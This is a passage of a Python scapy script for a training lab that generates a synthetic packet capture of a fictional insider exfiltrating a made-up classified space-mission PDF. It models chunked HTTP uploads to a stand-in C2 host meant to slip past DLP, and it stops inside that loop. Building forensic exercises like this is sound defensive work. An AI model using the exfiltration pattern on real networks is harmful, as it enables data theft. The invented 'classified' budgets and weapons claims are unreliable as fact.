#!/usr/bin/env python3
"""
Advanced Data Exfiltration PCAP Generator
Scenario: Insider threat at Artemis Space Agency exfiltrating mission-critical documents
Author: Security Training Lab
"""

from scapy.all import *
from scapy.layers.dns import DNS, DNSQR, DNSRR
from scapy.layers.http import HTTP, HTTPRequest, HTTPResponse
import random
import time
import os
from reportlab.lib.pagesizes import letter
from reportlab.pdfgen import canvas
from reportlab.lib.units import inch
import io
import hashlib
import base64

# Disable verbose output
conf.verb = 0

print("=" * 80)
print(" " * 20 + "ARTEMIS SPACE AGENCY")
print(" " * 15 + "DATA EXFILTRATION SCENARIO GENERATOR")
print("=" * 80)

# ===== SCENARIO DESCRIPTION =====
print("\n[SCENARIO BRIEFING]")
print("-" * 80)
print("""
INCIDENT TIMELINE: March 7, 2024 - 08:45 to 11:30 AM EST

Dr. Marcus Reynolds, Senior Systems Engineer at Artemis Space Agency, has been
acting suspiciously. Intelligence suggests he's been in contact with foreign
entities interested in lunar mission technology.

On this day, Dr. Reynolds accessed the classified "ARTEMIS-VII Mission Plan"
document containing technical specifications, budget details, and crew manifests.
He then exfiltrated this document using a sophisticated data chunking technique
to evade DLP (Data Loss Prevention) systems.

YOUR MISSION:
Analyze the network traffic capture to:
- Identify the exfiltration method and destination
- Reconstruct the stolen document
- Determine the timeline and data volume
- Find indicators of compromise (IOCs)
""")
print("-" * 80)

# ===== NETWORK CONFIGURATION =====
print("\n[+] Initializing network environment...")

# Network topology
INTERNAL_NETWORK = "10.50.25.0/24"
client_ip = "10.50.25.143"  # Dr. Reynolds' workstation
client_mac = "00:0c:29:3f:4a:8b"
gateway_ip = "10.50.25.1"
gateway_mac = "00:0c:29:a1:b2:c3"
dns_server = "10.50.25.10"  # Internal DNS
dns_server_mac = "00:0c:29:d4:e5:f6"

# External servers
attacker_server = "185.220.101.47"  # C2 server (looks like Tor exit node)
attacker_domain = "secure-cloud-backup.tech"

# Legitimate external servers for cover traffic
legitimate_servers = {
    "172.217.14.206": "www.google.com",
    "151.101.1.140": "www.reddit.com",
    "52.84.150.90": "d111111abcdef8.cloudfront.net",
    "13.107.21.200": "outlook.office365.com",
    "104.244.42.129": "api.twitter.com",
    "140.82.121.3": "github.com",
    "199.232.69.194": "github-production-release-asset-2e65be.s3.amazonaws.com"
}

# Internal servers
internal_servers = {
    "10.50.25.20": "artemis-intranet.local",
    "10.50.25.25": "mail.artemisspace.com",
    "10.50.25.30": "sharepoint.artemisspace.com",
    "10.50.25.35": "files.artemisspace.com"
}

packets = []

# ===== TIMESTAMP MANAGEMENT =====
# Start time: March 7, 2024, 08:45:00 EST
base_time = 1709818500.0
current_time = base_time

def advance_time(seconds):
    global current_time
    current_time += seconds + random.uniform(0.01, 0.5)
    return current_time

# ===== HELPER FUNCTIONS =====
def create_tcp_handshake(src_ip, dst_ip, sport, dport, seq_base):
    """Create complete TCP 3-way handshake"""
    syn = Ether(src=client_mac, dst=gateway_mac)/IP(src=src_ip, dst=dst_ip)/\
          TCP(sport=sport, dport=dport, flags='S', seq=seq_base, window=65535,
              options=[('MSS', 1460), ('SAckOK', '')])
    syn.time = advance_time(0.001)

    syn_ack = Ether(src=gateway_mac, dst=client_mac)/IP(src=dst_ip, dst=src_ip)/\
              TCP(sport=dport, dport=sport, flags='SA', seq=random.randint(1000, 9999),
                  ack=seq_base+1, window=65535, options=[('MSS', 1460)])
    syn_ack.time = advance_time(0.05)

    ack = Ether(src=client_mac, dst=gateway_mac)/IP(src=src_ip, dst=dst_ip)/\
          TCP(sport=sport, dport=dport, flags='A', seq=seq_base+1,
              ack=syn_ack[TCP].seq+1, window=65535)
    ack.time = advance_time(0.001)

    return [syn, syn_ack, ack], syn_ack[TCP].seq+1

def create_dns_query(domain, src_ip=client_ip, dns_ip=dns_server):
    """Create DNS query and response"""
    query_id = random.randint(1000, 65535)
    sport = random.randint(50000, 60000)

    query = Ether(src=client_mac, dst=gateway_mac)/IP(src=src_ip, dst=dns_ip)/\
            UDP(sport=sport, dport=53)/DNS(id=query_id, rd=1, qd=DNSQR(qname=domain))
    query.time = advance_time(0.001)

    # Determine response IP
    if domain == attacker_domain:
        response_ip = attacker_server
    elif domain in [v for v in legitimate_servers.values()]:
        response_ip = [k for k, v in legitimate_servers.items() if v == domain][0]
    elif domain in [v for v in internal_servers.values()]:
        response_ip = [k for k, v in internal_servers.items() if v == domain][0]
    else:
        response_ip = random.choice(list(legitimate_servers.keys()))

    response = Ether(src=gateway_mac, dst=client_mac)/IP(src=dns_ip, dst=src_ip)/\
               UDP(sport=53, dport=sport)/DNS(id=query_id, qr=1, aa=1, qd=DNSQR(qname=domain),
                   an=DNSRR(rrname=domain, ttl=300, rdata=response_ip))
    response.time = advance_time(0.02)

    return [query, response]

# ===== CREATE THE CLASSIFIED PDF DOCUMENT =====
print("[+] Generating classified document: ARTEMIS-VII Mission Plan...")

pdf_buffer = io.BytesIO()
c = canvas.Canvas(pdf_buffer, pagesize=letter)
width, height = letter

# Page 1 - Cover Page with Classification
c.setFillColorRGB(0.8, 0, 0)
c.rect(0.5*inch, height - 1.5*inch, width - 1*inch, 1*inch, fill=1)
c.setFillColorRGB(1, 1, 1)
c.setFont("Helvetica-Bold", 28)
c.drawCentredString(width/2, height - 1.1*inch, "TOP SECRET // SCI")

c.setFillColorRGB(0, 0, 0)
c.setFont("Helvetica-Bold", 24)
c.drawCentredString(width/2, height - 2.5*inch, "ARTEMIS VII")
c.setFont("Helvetica-Bold", 20)
c.drawCentredString(width/2, height - 3*inch, "Lunar South Pole Mission")
c.setFont("Helvetica-Bold", 16)
c.drawCentredString(width/2, height - 3.5*inch, "Comprehensive Flight Plan")

c.setFont("Helvetica", 12)
y = height - 4.5*inch
mission_details = [
    "Mission Designation: ARTEMIS-VII-2024",
    "Launch Date: October 15, 2024 | 03:42 UTC",
    "Launch Site: Kennedy Space Center, LC-39B",
    "Duration: 45 days (30 days surface operations)",
    "Landing Site: Shackleton Crater, Lunar South Pole",
    "",
    "Classification: TOP SECRET // SCI // NOFORN",
    "Control Number: ASA-2024-0847-TS",
    "Originator: Artemis Space Agency",
    "Date of Issue: February 28, 2024",
    "Authorized Recipients: Level 5 Clearance Only"
]

for line in mission_details:
    c.drawString(1.5*inch, y, line)
    y -= 0.3*inch

c.setFillColorRGB(0.8, 0, 0)
c.setFont("Helvetica-Bold", 10)
c.drawCentredString(width/2, 1.2*inch,
    "WARNING: UNAUTHORIZED DISCLOSURE SUBJECT TO CRIMINAL PENALTIES")
c.drawCentredString(width/2, 0.9*inch,
    "18 U.S.C. § 798 - Espionage Act Violation")
c.showPage()

# Page 2 - Mission Overview
c.setFont("Helvetica-Bold", 18)
c.drawString(1*inch, height - 1*inch, "I. MISSION OVERVIEW")

c.setFont("Helvetica", 11)
y = height - 1.5*inch
overview_text = [
    "STRATEGIC OBJECTIVES:",
    "",
    "The ARTEMIS-VII mission represents a paradigm shift in sustained lunar",
    "operations. This mission will establish the first permanent human presence",
    "at the Lunar South Pole, enabling continuous scientific research and",
    "resource utilization experiments.",
    "",
    "PRIMARY MISSION GOALS:",
    "  • Deploy and activate the Lunar Gateway habitat module",
    "  • Establish operational communications relay network",
    "  • Conduct geological surveys for water ice deposits (>1000 core samples)",
    "  • Test In-Situ Resource Utilization (ISRU) systems",
    "  • Deploy autonomous surface mobility systems",
    "  • Validate life support systems for 6-month duration missions",
    "",
    "CREW ROSTER:",
    "  Commander: Sarah Chen, Ph.D. (NASA) - Mission Specialist, Geology",
    "    Previous Flights: ISS Expedition 47, Artemis III",
    "    Security Clearance: TS/SCI",
    "",
    "  Pilot: Marcus Rodriguez (ESA) - Aerospace Engineer",
    "    Previous Flights: ISS Expedition 52, Artemis V",
    "    Security Clearance: NATO SECRET",
    "",
    "  Mission Specialist 1: Dr. Yuki Tanaka (JAXA) - Astrobiologist",
    "    Previous Flights: ISS Expedition 65",
    "    Security Clearance: TS/SCI (US), 特定秘密 (JPN)",
    "",
    "  Mission Specialist 2: Dr. James Morrison (CSA) - Systems Engineer",
    "    Previous Flights: Artemis IV, ISS Expedition 70",
    "    Security Clearance: TOP SECRET (CAN), TS/SCI (US)",
]

for line in overview_text:
    if y < 1.5*inch:
        c.showPage()
        y = height - 1*inch
    c.drawString(1*inch, y, line)
    y -= 0.22*inch

c.showPage()

# Page 3 - Technical Specifications
c.setFont("Helvetica-Bold", 18)
c.drawString(1*inch, height - 1*inch, "II. VEHICLE SPECIFICATIONS")

c.setFont("Helvetica", 11)
y = height - 1.5*inch
tech_specs = [
    "LAUNCH VEHICLE: Artemis Heavy Launch System (AHLS) Block 2",
    "",
    "PROPULSION SYSTEMS:",
    "  Core Stage:",
    "    • 4x RS-25E engines (512,000 lbf thrust each @ SL)",
    "    • Fuel: LH2/LOX (cryogenic propellants)",
    "    • Burn time: 480 seconds",
    "    • Total impulse: 2.048 million lbf",
    "",
    "  Solid Rocket Boosters:",
    "    • 2x Advanced Composite SRB-5 (3,600,000 lbf each)",
    "    • Burn time: 126 seconds",
    "    • Propellant: HTPB composite",
    "",
    "  Upper Stage (Exploration Upper Stage - EUS):",
    "    • 4x RL10C-3 engines (24,750 lbf each)",
    "    • Fuel: LH2/LOX",
    "    • Multiple restart capability (up to 6 burns)",
    "",
    "LUNAR LANDER MODULE: Artemis Descent/Ascent Vehicle (ADAV)",
    "  Descent Stage:",
    "    • 4x throttleable RL10 derivative engines",
    "    • Thrust range: 1,500 - 45,000 lbf (variable)",
    "    • Advanced LIDAR terrain mapping",
    "    • Hazard avoidance system with AI processing",
    "",
    "  Ascent Stage:",
    "    • Single pressure-fed hypergolic engine (7,500 lbf)",
    "    • Fuel: MMH/NTO (storable propellants)",
    "    • Redundant flight computers (triple redundancy)",
    "",
    "LIFE SUPPORT SYSTEMS:",
    "  Environmental Control:",
    "    • Closed-loop ECLSS (98.5% water recovery)",
    "    • Electrochemical O2 generation (5.5 kg/day capacity)",
    "    • Advanced CO2 scrubbing via molecular sieve beds",
    "    • Trace contaminant control assembly (TCCA)",
    "",
    "  Radiation Protection:",
    "    • Multi-layer shielding: polyethylene + aluminum composite",
    "    • Storm shelter with 20 g/cm² water wall equivalent",
    "    • Real-time dosimeter monitoring",
    "    • Solar particle event warning system",
    "",
    "  Thermal Control:",
    "    • Active cooling loops with ammonia working fluid",
    "    • Passive radiators (30 m² surface area)",
    "    • Multi-layer insulation (MLI) blankets",
]

for line in tech_specs:
    if y < 1.5*inch:
        c.showPage()
        y = height - 1*inch
    c.drawString(1*inch, y, line)
    y -= 0.22*inch

c.showPage()

# Page 4 - Communications
c.setFont("Helvetica-Bold", 18)
c.drawString(1*inch, height - 1*inch, "III. COMMUNICATIONS ARCHITECTURE")

c.setFont("Helvetica", 11)
y = height - 1.5*inch
comm_specs = [
    "PRIMARY COMMUNICATION SYSTEMS:",
    "",
    "  Ka-Band Deep Space Network (DSN):",
    "    • Frequency: 32 GHz downlink, 34.5 GHz uplink",
    "    • Data rate: 600 Mbps peak downlink, 50 Mbps uplink",
    "    • Antenna: 2.1m high-gain parabolic dish",
    "    • Ground stations: Goldstone, Madrid, Canberra",
    "    • 256-QAM modulation with Turbo coding",
    "",
    "  S-Band Backup System:",
    "    • Frequency: 2.2-2.3 GHz",
    "    • Data rate: 10 Mbps",
    "    • Omnidirectional antenna coverage",
    "    • Emergency voice/telemetry capability",
    "",
    "  Lunar Gateway Relay:",
    "    • Optical laser communications (622 Mbps)",
    "    • Wavelength: 1550 nm (near-infrared)",
    "    • Range: Up to 400,000 km Earth-Moon",
    "",
    "NAVIGATION SYSTEMS:",
    "  Primary Navigation:",
    "    • Inertial Measurement Unit: Honeywell LASEREF VI",
    "    • Ring laser gyroscope accuracy: 0.001°/hr drift",
    "    • Accelerometer accuracy: 10 µg",
    "",
    "  Star Tracker System:",
    "    • Quad-redundant CCD star cameras",
    "    • 20° x 20° field of view",
    "    • Update rate: 10 Hz",
    "    • Accuracy: 5 arcseconds (3-sigma)",
    "",
    "  Terrain Relative Navigation:",
    "    • Scanning LIDAR: 532 nm wavelength",
    "    • Range: 15 km maximum",
    "    • Resolution: 10 cm @ 1 km altitude",
    "    • Real-time hazard detection and avoidance",
]

for line in comm_specs:
    if y < 1.5*inch:
        c.showPage()
        y = height - 1*inch
    c.drawString(1*inch, y, line)
    y -= 0.22*inch

c.showPage()

# Page 5 - CLASSIFIED BUDGET (The crown jewel)
c.setFillColorRGB(0.8, 0, 0)
c.rect(0.5*inch, height - 1.2*inch, width - 1*inch, 0.7*inch, fill=1)
c.setFillColorRGB(1, 1, 1)
c.setFont("Helvetica-Bold", 20)
c.drawCentredString(width/2, height - 1*inch, "CLASSIFIED - BUDGET BREAKDOWN")

c.setFillColorRGB(0, 0, 0)
c.setFont("Helvetica", 11)
y = height - 1.8*inch

budget_details = [
    "TOTAL MISSION COST: $8.7 Billion USD",
    "",
    "ITEMIZED BREAKDOWN:",
    "",
    "Launch Vehicle Systems:                              $2,850,000,000",
    "  - Core stage manufacturing and assembly              $1,200,000,000",
    "  - Solid rocket boosters (2 units)                      $850,000,000",
    "  - Upper stage development                              $800,000,000",
    "",
    "Lunar Lander Development:                            $1,750,000,000",
    "  - Descent stage (contractor: Lockheed Martin)          $950,000,000",
    "  - Ascent stage (contractor: Northrop Grumman)          $600,000,000",
    "  - Guidance and navigation systems                      $200,000,000",
    "",
    "Habitat and Surface Systems:                         $1,450,000,000",
    "  - Inflatable habitat module                            $650,000,000",
    "  - Life support systems integration                     $400,000,000",
    "  - Power generation (nuclear RTG)                       $400,000,000",
    "",
    "Communications Infrastructure:                         $620,000,000",
    "  - Ka-band DSN upgrades                                 $300,000,000",
    "  - Lunar relay satellites (2 units)                     $320,000,000",
    "",
    "Scientific Payload:                                    $480,000,000",
    "  - Geological survey equipment                          $180,000,000",
    "  - ISRU demonstration unit                              $150,000,000",
    "  - Biological research modules                          $150,000,000",
    "",
    "Crew Training and Support:                             $550,000,000",
    "  - Mission-specific training (18 months)                $280,000,000",
    "  - Medical screening and preparation                     $90,000,000",
    "  - Simulation facility operations                       $180,000,000",
    "",
    "Mission Operations:                                    $400,000,000",
    "  - Mission control center upgrades                      $150,000,000",
    "  - Flight operations team (24/7 for 60 days)            $120,000,000",
    "  - Data processing and analysis                         $130,000,000",
    "",
    "Contingency and Reserve:                               $600,000,000",
    "",
    "════════════════════════════════════════════════════════════════",
    "",
    "CLASSIFIED PAYLOAD SECTION:",
    "",
    "Advanced Reconnaissance Systems:                       $380,000,000",
    "  - Synthetic aperture radar satellites (3 units)        $250,000,000",
    "    Contractor: Raytheon Intelligence & Space",
    "    Capability: 0.3m resolution, all-weather imaging",
    "  - Quantum-encrypted communication node                 $130,000,000",
    "    Contractor: classified",
    "    Purpose: Secure military communications relay",
    "",
    "Experimental Weapons System (Project GUARDIAN):        $450,000,000",
    "  - Kinetic energy interceptor prototypes (6 units)      $280,000,000",
    "  - Targeting and tracking subsystems                    $170,000,000",
    "  Note: Designed for orbital debris mitigation (cover story)",
    "  Actual purpose: Anti-satellite capability testing",
]

for line in budget_details:
    if y < 1.2*inch:
        c.showPage()
        c.setFillColorRGB(0.8, 0, 0)
        c.rect(0.5*inch, height - 0.8*inch, width - 1*inch, 0.5*inch, fill=1)
        c.setFillColorRGB(1, 1, 1)
        c.setFont("Helvetica-Bold", 14)
        c.drawCentredString(width/2, height - 0.6*inch, "CLASSIFIED - PAGE CONTINUED")
        c.setFillColorRGB(0, 0, 0)
        c.setFont("Helvetica", 11)
        y = height - 1.2*inch
    c.drawString(1*inch, y, line)
    y -= 0.22*inch

c.showPage()

# Page 6 - Contractor Information
c.setFont("Helvetica-Bold", 18)
c.drawString(1*inch, height - 1*inch, "IV. CONTRACTOR INFORMATION")

c.setFont("Helvetica", 11)
y = height - 1.5*inch
contractors = [
    "PRIME CONTRACTOR: AeroSpace Dynamics Corporation",
    "  Contract Value: $4.2 Billion",
    "  Responsibility: Overall systems integration",
    "  Contact: James Mitchell, Program Director",
    "  Security Clearance: TS/SCI with polygraph",
    "",
    "PROPULSION SYSTEMS: Blue Ridge Rocket Systems LLC",
    "  Contract Value: $1.8 Billion",
    "  Engines: RS-25E production and certification",
    "  Facility: Stennis Space Center, Mississippi",
    "",
    "AVIONICS: Quantum Tek Industries",
    "  Contract Value: $890 Million",
    "  Deliverables: Flight computers, IMU, star trackers",
    "  Classified work: Encryption modules (NSA certified)",
    "",
    "LIFE SUPPORT: BioSphere Technologies Ltd",
    "  Contract Value: $650 Million",
    "  Systems: ECLSS, thermal control, radiation shielding",
    "",
    "CLASSIFIED SYSTEMS: [REDACTED]",
    "  Contract Value: $830 Million",
    "  Note: Contractor name withheld per NSA guidance",
    "  Work statement: Advanced reconnaissance and comm systems",
    "",
    "════════════════════════════════════════════════════════════════",
    "",
    "SECURITY PROTOCOLS:",
    "",
    "All contractors must maintain ITAR compliance and possess facility",
    "clearances. Classified subsystems are compartmentalized under Special",
    "Access Programs (SAP) with need-to-know restrictions.",
    "",
    "Weekly security audits conducted by Defense Counterintelligence and",
    "Security Agency (DCSA). Any anomalous data transfers or unauthorized",
    "access attempts must be reported within 1 hour to:",
    "",
    "  Security Operations Center: +1-321-867-5309",
    "  Email: security-incidents@artemisspace.com",
    "  After hours: Contact FBI Field Office (Orlando)",
]

for line in contractors:
    if y < 1.5*inch:
        c.showPage()
        y = height - 1*inch
    c.drawString(1*inch, y, line)
    y -= 0.22*inch

c.showPage()

# Final page - Document control
c.setFont("Helvetica-Bold", 18)
c.drawString(1*inch, height - 1*inch, "V. DOCUMENT CONTROL")

c.setFont("Helvetica", 11)
y = height - 1.5*inch
control_info = [
    "CLASSIFICATION AUTHORITY:",
    "  Derived from: Executive Order 13526, Section 1.4(a)(b)(d)",
    "  Classified by: Dr. Elizabeth Hartman, Security Director",
    "  Reason: 1.4(a) Military plans, (b) Foreign relations, (d) Science/Tech",
    "  Declassify on: 20490228 (25 years from issue)",
    "",
    "DISTRIBUTION LIST:",
    "  1. Administrator, Artemis Space Agency",
    "  2. Mission Commander Sarah Chen",
    "  3. Flight Director Robert Williams",
    "  4. Chief Engineer Patricia Lopez",
    "  5. Security Director Elizabeth Hartman",
    "  6. [REDACTED] - National Security Council",
    "  7. [REDACTED] - Department of Defense",
    "",
    "REPRODUCTION RESTRICTIONS:",
    "  This document may not be reproduced without authorization from the",
    "  originating office. Electronic copies must be stored only on approved",
    "  SIPRNET systems with full-disk encryption.",
    "",
    "DESTRUCTION REQUIREMENTS:",
    "  When no longer needed, destroy by burning, pulping, or cross-cut",
    "  shredding (NSA/CSS specification). Record destruction in document",
    "  accountability system within 24 hours.",
    "",
    "UNAUTHORIZED DISCLOSURE:",
    "  Unauthorized disclosure of this information could reasonably be expected",
    "  to cause EXCEPTIONALLY GRAVE damage to national security. Violators",
    "  subject to prosecution under 18 U.S.C. § 798 (Espionage Act).",
    "",
    "  Maximum penalties:",
    "    - 10 years imprisonment",
    "    - $10,000 fine",
    "    - Loss of security clearance (permanent)",
]

for line in control_info:
    c.drawString(1*inch, y, line)
    y -= 0.22*inch

c.setFillColorRGB(0.8, 0, 0)
c.rect(0.5*inch, 1.2*inch, width - 1*inch, 0.6*inch, fill=1)
c.setFillColorRGB(1, 1, 1)
c.setFont("Helvetica-Bold", 12)
c.drawCentredString(width/2, 1.6*inch, "TOP SECRET // SCI // NOFORN")
c.drawCentredString(width/2, 1.35*inch, "ASA-2024-0847-TS")

c.save()

pdf_data = pdf_buffer.getvalue()
pdf_size_kb = len(pdf_data) / 1024
print(f"    Document generated: {len(pdf_data):,} bytes ({pdf_size_kb:.2f} KB)")
print(f"    Pages: 6 | Classification: TOP SECRET")

# Calculate document hash
pdf_md5 = hashlib.md5(pdf_data).hexdigest()
pdf_sha256 = hashlib.sha256(pdf_data).hexdigest()
print(f"    MD5: {pdf_md5}")
print(f"    SHA256: {pdf_sha256}")

# ===== SPLIT DOCUMENT INTO CHUNKS =====
print("\n[+] Preparing data exfiltration chunks...")
CHUNK_SIZE = 4096  # 4KB chunks (smaller = more chunks = larger PCAP)
chunks = []

for i in range(0, len(pdf_data), CHUNK_SIZE):
    chunk = pdf_data[i:i+CHUNK_SIZE]
    chunks.append(chunk)

print(f"    Total chunks: {len(chunks)}")
print(f"    Chunk size: {CHUNK_SIZE} bytes ({CHUNK_SIZE/1024:.1f} KB)")
print(f"    Transmission method: HTTP POST multipart/form-data")

# Add padding to create more data if PDF is small
# This simulates additional files being exfiltrated
additional_files = 5
for file_num in range(additional_files):
    print(f"    Adding decoy file {file_num + 1}/{additional_files}...")
    # Generate fake data to pad the PCAP
    fake_data = bytes([random.randint(0, 255) for _ in range(len(pdf_data))])
    for i in range(0, len(fake_data), CHUNK_SIZE):
        chunk = fake_data[i:i+CHUNK_SIZE]
        chunks.append(chunk)

print(f"    Total chunks after padding: {len(chunks)}")
print(f"    Estimated exfiltration time: {len(chunks) * 42 / 60:.1f} minutes")

# ===== PHASE 1: NORMAL MORNING ACTIVITY (08:45 - 09:15) =====
print("\n[PHASE 1] Normal morning activity (08:45 - 09:15 AM)")
print("-" * 80)

# System boot - ARP requests
print("  [08:45:02] Workstation ARP requests...")
for ip in ["10.50.25.1", "10.50.25.10", "10.50.25.20"]:
    arp_req = Ether(src=client_mac, dst="ff:ff:ff:ff:ff:ff")/\
              ARP(op=1, hwsrc=client_mac, psrc=client_ip, pdst=ip)
    arp_req.time = advance_time(0.1)
    packets.append(arp_req)

    # ARP reply
    target_mac = "00:0c:29:" + ":".join([f"{random.randint(0,255):02x}" for _ in range(3)])
    arp_reply = Ether(src=target_mac, dst=client_mac)/\
                ARP(op=2, hwsrc=target_mac, psrc=ip, hwdst=client_mac, pdst=client_ip)
    arp_reply.time = advance_time(0.01)
    packets.append(arp_reply)

# DNS queries for internal resources
print("  [08:45:15] Accessing internal resources...")
internal_domains = [
    "artemis-intranet.local",
    "mail.artemisspace.com",
    "sharepoint.artemisspace.com"
]

for domain in internal_domains:
    packets.extend(create_dns_query(domain))

# Email client connecting
print("  [08:46:30] Email client connecting (Outlook)...")
mail_server = "10.50.25.25"
sport = random.randint(50000, 51000)

# IMAP connection
handshake, ack_seq = create_tcp_handshake(client_ip, mail_server, sport, 993, 40000)
packets.extend(handshake)

# IMAP greeting
imap_greeting = b"* OK [CAPABILITY IMAP4rev1] Artemis Mail Server Ready\r\n"
greeting_pkt = Ether(src=gateway_mac, dst=client_mac)/IP(src=mail_server, dst=client_ip)/\
               TCP(sport=993, dport=sport, flags='PA', seq=ack_seq, ack=40001)/Raw(load=imap_greeting)
greeting_pkt.time = advance_time(0.05)
packets.append(greeting_pkt)

# Login command
login_cmd = f"A001 LOGIN reynolds@artemisspace.com ********\r\n".encode()
login_pkt = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=mail_server)/\
            TCP(sport=sport, dport=993, flags='PA', seq=40001, ack=ack_seq+len(imap_greeting))/\
            Raw(load=login_cmd)
login_pkt.time = advance_time(0.1)
packets.append(login_pkt)

# Web browsing to legitimate sites
print("  [08:48:00] Web browsing activity...")
legitimate_domains = [
    "www.google.com",
    "outlook.office365.com",
    "github.com",
    "www.reddit.com"
]

for idx, domain in enumerate(legitimate_domains):
    packets.extend(create_dns_query(domain))

    # Find matching server IP or use a default
    matching_ips = [k for k, v in legitimate_servers.items() if v == domain]
    if matching_ips:
        server_ip = matching_ips[0]
    else:
        server_ip = list(legitimate_servers.keys())[idx % len(legitimate_servers)]

    sport = 52000 + idx

    # HTTPS connection
    handshake, ack_seq = create_tcp_handshake(client_ip, server_ip, sport, 443, 50000+idx*1000)
    packets.extend(handshake)

    # TLS Client Hello (abbreviated)
    tls_hello = b"\x16\x03\x01\x00\xf0\x01\x00\x00\xec\x03\x03" + bytes([random.randint(0,255) for _ in range(32)])
    hello_pkt = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=server_ip)/\
                TCP(sport=sport, dport=443, flags='PA', seq=50001+idx*1000, ack=ack_seq)/\
                Raw(load=tls_hello)
    hello_pkt.time = advance_time(0.5)
    packets.append(hello_pkt)

    # TLS Server Hello
    tls_server_hello = b"\x16\x03\x03\x00\x51\x02\x00\x00\x4d\x03\x03" + bytes([random.randint(0,255) for _ in range(32)])
    server_hello_pkt = Ether(src=gateway_mac, dst=client_mac)/IP(src=server_ip, dst=client_ip)/\
                       TCP(sport=443, dport=sport, flags='PA', seq=ack_seq, ack=50001+idx*1000+len(tls_hello))/\
                       Raw(load=tls_server_hello)
    server_hello_pkt.time = advance_time(0.08)
    packets.append(server_hello_pkt)

    advance_time(random.uniform(5, 15))

# ===== PHASE 2: SUSPICIOUS RECONNAISSANCE (09:15 - 09:30) =====
print("\n[PHASE 2] Suspicious reconnaissance activity (09:15 - 09:30 AM)")
print("-" * 80)

advance_time(180)  # 3 minutes gap

# Access to classified document server
print("  [09:18:22] Accessing classified document repository...")
packets.extend(create_dns_query("files.artemisspace.com"))

file_server = "10.50.25.35"
sport = 53500

handshake, ack_seq = create_tcp_handshake(client_ip, file_server, sport, 443, 60000)
packets.extend(handshake)

# HTTPS request for the classified document
http_get = """GET /classified/mission-plans/ARTEMIS-VII-2024-0847-TS.pdf HTTP/1.1\r
Host: files.artemisspace.com\r
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0\r
Accept: application/pdf,*/*\r
Cookie: session=eyJ1c2VyIjoicmV5bm9sZHMiLCJjbGVhcmFuY2UiOiJ0cy1zY2kifQ\r
Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...\r
Connection: keep-alive\r
\r
"""

get_pkt = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=file_server)/\
          TCP(sport=sport, dport=443, flags='PA', seq=60001, ack=ack_seq)/Raw(load=http_get.encode())
get_pkt.time = advance_time(0.1)
packets.append(get_pkt)

# HTTP 200 OK with PDF data (simulated in encrypted TLS)
http_response = """HTTP/1.1 200 OK\r
Server: nginx/1.22.1\r
Date: Thu, 07 Mar 2024 14:18:23 GMT\r
Content-Type: application/pdf\r
Content-Length: {}\r
Content-Disposition: attachment; filename="ARTEMIS-VII-2024-0847-TS.pdf"\r
X-Content-Type-Options: nosniff\r
Strict-Transport-Security: max-age=31536000\r
\r
""".format(len(pdf_data))

# Send response header
resp_pkt = Ether(src=gateway_mac, dst=client_mac)/IP(src=file_server, dst=client_ip)/\
           TCP(sport=443, dport=sport, flags='PA', seq=ack_seq, ack=60001+len(http_get.encode()))/\
           Raw(load=http_response.encode())
resp_pkt.time = advance_time(0.05)
packets.append(resp_pkt)

# Simulate encrypted PDF data transfer (in chunks)
print("  [09:18:24] Downloading classified document (encrypted)...")
for i in range(0, len(pdf_data), 1460):
    chunk = pdf_data[i:i+1460]
    data_pkt = Ether(src=gateway_mac, dst=client_mac)/IP(src=file_server, dst=client_ip)/\
               TCP(sport=443, dport=sport, flags='PA',
                   seq=ack_seq+len(http_response.encode())+i,
                   ack=60001+len(http_get.encode()))/Raw(load=chunk)
    data_pkt.time = advance_time(0.001)
    packets.append(data_pkt)

print(f"    Document downloaded: {len(pdf_data)} bytes")

# Connection close
fin_pkt = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=file_server)/\
          TCP(sport=sport, dport=443, flags='FA',
              seq=60001+len(http_get.encode()),
              ack=ack_seq+len(http_response.encode())+len(pdf_data))
fin_pkt.time = advance_time(0.1)
packets.append(fin_pkt)

# ===== PHASE 3: DNS QUERY FOR C2 SERVER (09:45) =====
print("\n[PHASE 3] Initial C2 contact (09:45 AM)")
print("-" * 80)

advance_time(900)  # 15 minute gap

print(f"  [09:45:12] DNS query for suspicious domain: {attacker_domain}")
packets.extend(create_dns_query(attacker_domain))
print(f"    Resolved to: {attacker_server}")

# Port scan to verify C2 is alive (stealthy)
print("  [09:45:18] Testing connectivity to C2 server...")
for port in [80, 443, 8080]:
    sport = random.randint(54000, 55000)
    syn = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=attacker_server)/\
          TCP(sport=sport, dport=port, flags='S', seq=random.randint(10000, 50000))
    syn.time = advance_time(0.5)
    packets.append(syn)

    if port == 443:
        # Only port 443 is open
        syn_ack = Ether(src=gateway_mac, dst=client_mac)/IP(src=attacker_server, dst=client_ip)/\
                  TCP(sport=port, dport=sport, flags='SA',
                      seq=random.randint(10000, 50000), ack=syn[TCP].seq+1)
        syn_ack.time = advance_time(0.08)
        packets.append(syn_ack)

        rst = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=attacker_server)/\
              TCP(sport=sport, dport=port, flags='R', seq=syn[TCP].seq+1)
        rst.time = advance_time(0.01)
        packets.append(rst)
    else:
        # Other ports closed
        rst = Ether(src=gateway_mac, dst=client_mac)/IP(src=attacker_server, dst=client_ip)/\
              TCP(sport=port, dport=sport, flags='RA', seq=0, ack=syn[TCP].seq+1)
        rst.time = advance_time(0.08)
        packets.append(rst)

# ===== PHASE 4: DATA EXFILTRATION (10:00 - 11:15) =====
print("\n[PHASE 4] Data exfiltration in progress (10:00 - 11:15 AM)")
print("-" * 80)

advance_time(900)  # 15 minute gap

exfil_start_port = 55100
boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW"

for chunk_num, chunk_data in enumerate(chunks):
    if chunk_num > 0:
        advance_time(42)  # 42 seconds between chunks (irregular timing)

    progress = (chunk_num + 1) / len(chunks) * 100
    print(f"  [+] Chunk {chunk_num+1}/{len(chunks)} ({len(chunk_data)} bytes) - {progress:.1f}% complete")

    sport = exfil_start_port + chunk_num
    seq_base = 70000 + chunk_num * 10000

    # TCP handshake
    handshake, ack_seq = create_tcp_handshake(client_ip, attacker_server, sport, 443, seq_base)
    packets.extend(handshake)

